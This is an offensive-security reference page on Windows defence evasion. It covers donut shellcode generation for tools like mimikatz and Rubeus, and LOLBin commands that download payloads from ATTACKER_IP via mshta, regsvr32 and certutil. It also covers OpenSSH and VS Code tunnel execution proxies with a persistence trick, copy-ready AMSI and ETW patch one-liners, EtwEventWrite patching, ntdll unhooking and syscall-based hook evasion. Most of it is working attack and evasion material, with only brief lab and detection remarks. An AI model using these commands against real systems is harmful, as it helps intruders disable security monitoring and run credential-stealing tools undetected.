# Windows Evasion — Shellcode Loaders, LOLBins, AMSI/ETW & Syscalls

Delivery-side evasion: donut PE-to-shellcode, LOLBin execution proxies, AMSI and ETW bypass, ntdll unhooking, direct/indirect syscalls. Hub: `references/windows-evasion.md`.

## donut — PE to shellcode

[donut](https://github.com/TheWover/donut) converts any PE (EXE/DLL, .NET assembly, VBS, JS, XSL) into position-independent **shellcode** (hosting the CLR in-memory for .NET). It packages the payload — it does not execute it; you still need a delivery primitive (C2 `execute-shellcode`, injection, in-memory loader). In Exegol it is the `donut-shellcode` Python package (no CLI binary).

### Python API

```python
import donut

shellcode = donut.create(
    file="payload.exe",          # input: EXE, DLL, .NET assembly, VBS, JS, XSL
    arch=2,                      # 1=x86, 2=amd64, 3=both (default)
    bypass=3,                    # AMSI/WLDP/ETW: 1=none, 2=abort on fail, 3=continue on fail (default)
    compress=1,                  # 1=none (default), 2=aPLib, 3=LZNT1, 4=Xpress, 5=Xpress Huffman
    entropy=3,                   # 1=none, 2=random names, 3=random+encryption (default)
    format=1,                    # 1=bin, 2=base64, 3=c, 4=ruby, 5=python, 6=powershell, 7=csharp, 8=hex
    exit_opt=1,                  # 1=exit thread (default), 2=exit process, 3=block
    output="loader.bin",         # output path (default)
)
# shellcode is also returned as bytes (None on failure)
```

### Common recipes

**Native EXE → shellcode (lab/CTF, AMSI/WLDP/ETW bypass on):**

```python
sc = donut.create(file="/workspace/tmp/ligolo-agent.exe", arch=2, bypass=3)
```

**.NET assembly with class+method (e.g. Rubeus, Seatbelt):**

```python
sc = donut.create(file="/workspace/tmp/Rubeus.exe", arch=2, bypass=3,
                  cls="Rubeus.Program", method="Main", params="kerberoast")
```

**Output as Python byte array (for a custom loader script):**

```python
sc = donut.create(file="/workspace/tmp/mimikatz.exe", arch=2, bypass=3,
                  format=5, output="/workspace/tmp/loader.py")
```

**Compressed + encrypted (smaller wire size):**

```python
sc = donut.create(file="/workspace/tmp/payload.exe", arch=2, bypass=3,
                  compress=2, entropy=3)
```

### Key flags

| Flag | What it does | Lab/CTF note |
|---|---|---|
| `bypass=3` | Patches AMSI, WLDP, and ETW in the loader before the payload runs | Default, almost always what you want |
| `compress=2` (aPLib) | Shrinks shellcode; useful for size-constrained injection | Adds a few ms decompression |
| `entropy=3` | Random API names + Chaskey-128 encryption of the payload | Default; `entropy=1` for debugging |
| `exit_opt=1` | Exit thread only (don't kill the host process) | Use `3` (block) if the host must stay alive |
| `format` | Output encoding; `1` for raw injection, `5`/`6`/`7` for embedding in a loader script | Pick to match your delivery |

### What donut does NOT do

- **Execute the shellcode.** You need a separate primitive: C2 `execute-shellcode`, a
  custom loader (VirtualAlloc → copy → CreateThread), process injection (early bird,
  APC queue, NtCreateThreadEx), or a LOLBin that accepts shellcode.
- **Evade behavioral EDR.** The shellcode itself bypasses AMSI/WLDP/ETW, but the *injection method* is what real EDR flags — VirtualAllocEx + WriteProcessMemory + CreateRemoteThread is a primary detection pattern. Against real EDR see `references/windows-evasion-syscalls.md` → Detection-aware execution primitives.

## LOLBin execution proxies

When direct execution of unsigned binaries is blocked (AppLocker/SRP) or you want a less obvious process tree, proxy through a **signed Windows binary** (LOLBin):

| LOLBin | What it runs | Example |
|---|---|---|
| `rundll32` | DLL export or JS/VBS | `rundll32 payload.dll,EntryPoint` |
| `mshta` | HTA (HTML+VBS/JS) | `mshta http://ATTACKER_IP/shell.hta` |
| `msbuild` | Inline C# task in .csproj/.xml | `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.xml` |
| `installutil` | .NET assembly (via Uninstall handler) | `installutil /logfile= /LogToConsole=false /U payload.dll` |
| `regsvr32` | COM scriptlet (remote .sct) | `regsvr32 /s /n /u /i:http://ATTACKER_IP/s.sct scrobj.dll` |
| `cscript/wscript` | VBS/JS scripts | `cscript //nologo payload.vbs` |
| `certutil` | Decode+write (B64→binary) | `certutil -urlcache -split -f http://ATTACKER_IP/p.exe p.exe` |

`msbuild`/`installutil` live in the .NET framework directory (often AppLocker-allowed) and run arbitrary inline C# — compiled, so AMSI never sees it and the .csproj/.xml isn't signatured.

### OpenSSH, VS Code's tunnel and WSL containers as proxies

**Assumption:** a rule that allows what Microsoft signs runs only what Microsoft wrote, and a block list of the binaries
above is complete.
**Signal:** `C:\Windows\System32\OpenSSH\`, a `code-tunnel.exe` in a VS Code `bin\`, `C:\Program Files\WSL\wslc.exe`
(Windows 11, WSL 2.9.3 or higher); in telemetry, one of them with a child or a DLL from a user's directory.

| LOLBin | What it runs | Example |
|---|---|---|
| `ssh`, `scp`, `sftp` | A command as the connection's proxy; no server is needed | `ssh -o ProxyCommand="<CMD>" .` · `scp -o ProxyCommand="<CMD>" . localhost:.` · `sftp -o ProxyCommand="<CMD>" .` |
| `scp`, `sftp` | A program in the place of `ssh.exe` (`sftp -S` wants its absolute path) | `scp -S "<CMD>" . localhost:.` · `sftp -D "<CMD>"` · `sftp -S "C:\Windows\System32\cmd.exe /c <CMD>" localhost` |
| `ssh`, `scp`, `sftp` | A command during the key exchange, before any login: an SSH server must answer, so use your own | `ssh -o StrictHostKeyChecking=no -o "KnownHostsCommand=C:\Windows\System32\cmd.exe /c <CMD>" x@ATTACKER_IP` (`scp` wants each `\` doubled) |
| `ssh`, `scp` | A DLL, local or on a share; one that does not export `C_GetFunctionList` ends the client early | `ssh -o PKCS11Provider="C:\\<dir>\\m.dll" x@ATTACKER_IP` |
| `ssh-keygen` | A DLL; the program then fails with code 255, after `DllMain` ran | `ssh-keygen -D C:\<dir>\m.dll` |
| `code-tunnel` | `<dir>\bin\code.cmd`, neither signed nor checked | `code-tunnel.exe version use stable --install-dir C:\<dir>`, then `code-tunnel.exe ext list` |
| `wslc`, and `container.exe`, the same file under another name | A command in a Linux container with the user's files mounted | `wslc run --rm -v C:\Users\Public:/host <image> sh -c "<CMD>"` |

**Test:** first run your own unsigned marker script or DLL directly: it must be blocked, or there is nothing to bypass.
Then the same through one proxy. The OpenSSH options take the command's output for the connection and show none of it, so
let the marker write a file: `cmd /c echo <marker> > C:\Users\Public\<marker>.txt`. Each file you place is a
`state-change`, registered and removed. For `wslc`, take an image that `wslc image list` already shows: any other is
pulled from a registry.
**`code-tunnel` keeps its choice**, a persistence with a gate of its own: each later call that goes to the editor
(`ext list`, a file to open) runs your script again, the user's calls too. Copy
`%USERPROFILE%\.vscode\cli\versions.json` first; to undo, put the copy back, or delete the file where there was none.
`version use stable` alone keeps your directory, and the file holds the path as character codes, so read it with
`code-tunnel.exe version show`.
**Proof:** the marker, written by a child of the signed binary or by the DLL inside it, while the direct run stays
blocked.
**Not it:** a host with no application control, where this changes the process tree and nothing else; a gain of rights:
all of it runs as the same user; a jump host's `ProxyCommand` in the user's own `%USERPROFILE%\.ssh\config`. Options read
from that file or by `-F` do not show on the command line: a detection that reads only the command line misses them.
**Next:** what the policy allows → `references/windows-evasion-policy.md` § WDAC and signed-application bypasses; what the
sensor sees of a container → `references/wsl.md`.

## AMSI bypass

In-memory **PowerShell / VBScript / JScript** still passes through **AMSI**, which scans
script *content* at runtime — so a flagged script fails even fully in memory. Three
classes of bypass, cheapest first:

### Sidestep: don't use a scripting engine

AMSI hooks **script hosts** (PowerShell, wscript/cscript, Office VBA, .NET 4.8+ Assembly.Load). Run **compiled** in-memory — `execute-assembly`, `donut`+loader, `msbuild` inline C# — and the script engine never sees the payload. First choice.

### Patch: break AMSI in the current process

Modify `amsi.dll` in-process so it stops scanning. Two well-known targets:

**amsiInitFailed** — set the internal flag that marks AMSI as broken:

```powershell
[Ref].Assembly.GetType('System.Management.Automation.Amsi'+'Utils').GetField('amsi'+'InitFailed','NonPublic,Static').SetValue($null,$true)
```

**AmsiScanBuffer patch** — overwrite the function's entry point so it returns clean:

```powershell
$a=[Ref].Assembly.GetType('System.Management.Automation.Amsi'+'Utils')
$f=$a.GetField('amsiC'+'ontext','NonPublic,Static')
[Runtime.InteropServices.Marshal]::WriteInt32($f.GetValue($null),0x41414141)
```

Both are single-process, session-scoped (survive until that PowerShell process exits).
The string-splitting (`'Amsi'+'Utils'`) is itself AMSI evasion — Defender's AMSI
signatures flag the plain strings.

⚠️ **Both one-liners are heavily signatured** — against current Defender the patch itself is the detection. Variants: different obfuscation (string construction, base64+runtime decode, `Invoke-Obfuscation`); a different field/offset (resolve `AmsiScanBuffer` dynamically, write `xor eax,eax; ret` at entry); or force init failure by corrupting `amsiContext` ("crash it closed" — loud but works). With script-block logging on a tuned EDR, prefer **Sidestep**: no script engine, nothing to patch.

**PowerShell v2 downgrade** — if .NET 2.0.50727 is installed, `powershell -v 2` runs a
PS engine with no AMSI support at all. Rare on modern builds but still present on some
Server 2016/2019.

### Obfuscate: make the payload look different

Encode/obfuscate the script (`Invoke-Obfuscation`, string substitution, base64+runtime decode) — usually enough vs stock Defender, fragile against behavioral EDR.

## ETW bypass

**Event Tracing for Windows** logs PowerShell script blocks, AMSI events, and .NET
assembly loads — even after an AMSI bypass, ETW can still record what ran. Patch the
provider in-process:

```powershell
[Reflection.Assembly]::LoadWithPartialName('System.Core').GetType('System.Diagnostics.Eventing.EventProvider').GetField('m_enabled','NonPublic,Instance').SetValue([Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider').GetField('etwProvider','NonPublic,Static').GetValue($null),0)
```

This disables the PowerShell ETW provider for the current process. Like AMSI patching,
it's session-scoped and single-process.

**Native patch — `EtwEventWrite` in ntdll.** For non-PowerShell loaders
(custom C/Rust loaders, injected shellcode), patch
`ntdll!EtwEventWrite`'s first bytes to `xor eax,eax; ret` (return STATUS_SUCCESS
immediately) — every ETW event the *current process* would emit through that
export goes dark, including the .NET runtime's assembly-load events if you host
the CLR. Resolve the address dynamically at runtime (GetModuleHandle/GetProcAddress
on ntdll — never hardcode), VirtualProtect the page RWX, write, restore.

Userland ETW patches blind *your own process's* providers only; kernel-mode loggers and other processes' telemetry stay live. ETW patching is hygiene, not invisibility.

Key provider GUIDs to know:
- `{2A576B87-09A7-520E-C21A-4942F0271D67}` — Microsoft-Antimalware-Scan-Interface
- `{A0C1853B-5C40-4B15-8766-3CF1C58F985A}` — Microsoft-Windows-PowerShell
- `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}` — Microsoft-Windows-Threat-Intelligence
- `{E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4}` — Microsoft-Windows-DotNETRuntime (the assembly-load/.NET-event provider — the one `execute-assembly` and donut-hosted CLR trips)

## ntdll unhooking

If syscalls (next section) aren't an option, restore a clean ntdll in
*your own process* so the EDR's userland hooks stop intercepting. Two
mechanics:

- **Fresh-copy overwrite.** Read `C:\Windows\System32\ntdll.dll` from disk
  *as data* (the on-disk copy is unhooked — hooks are applied per-process
  at load), locate its `.text` section, then `VirtualProtect` your
  process's ntdll `.text` RW and `memcpy` the clean bytes over the hooked
  ones. Works because the EDR almost never re-patches a live process.
- **KnownDlls re-map.** `NtOpenSection("\KnownDlls\ntdll.dll")` +
  `NtMapViewOfSection` maps the loader's own pristine image-section object
  and copy from there — no file read, same clean bytes.

Detection: some EDRs watch for second ntdll mappings/protection flips in
*any* process, and behavior sensors flag `VirtualProtect` on a module's
`.text`. Quieter than the standard injection trio but not free; syscalls
usually subsume this.

## Direct and indirect syscalls

The cleanest answer to userland hooks: don't call the hooked export at all.
Every ntdll `Nt*` export is a thin stub ending in the `syscall` instruction
with the syscall number (SSN) in `eax` — call the syscall yourself and the
EDR's hook (which lives in the stub's prologue) never executes.

- **Direct syscall** — you execute the `syscall` instruction from your own
  code: resolve the SSN, set `eax`, jump to a `syscall` stub you generated.
  Skips the hook; downside: the *return address* is in your own (possibly
  unbacked) memory — stack-inspecting EDRs can flag that.
- **Indirect syscall** — jump to the real `syscall; ret` gadget *inside
  ntdll's own .text* instead of your own stub. Return address lands in
  ntdll → passes the stack-return check. The current default choice.
- **SSN resolution** (never hardcode — SSNs move between Windows builds):
  **HellsGate** reads the SSN out of the target stub's `mov eax, SSN`
  bytes; **HalosGate/TartarusGate** handle *hooked* stubs by walking
  adjacent stubs (SSNs are sequential across neighboring functions) and
  deriving the target's number from a clean neighbor ± the index delta.
- **Generation** — [SysWhispers3](https://github.com/klezVirus/SysWhispers3)
  emits ready-to-compile direct/indirect stubs for the syscall set you name
  (with an egg-hunting mode for runtime resolution). Feed the output into
  your custom loader; combine with donut shellcode for the payload half.

In a **lab/CTF** none of this is needed — stock Defender doesn't hook.
Against a real EDR it's the baseline price of admission for a hand-rolled
loader: an unhooked, syscall-based loader with indirect stubs defeats the
hook layer entirely, leaving only the behavioral/telemetry game.
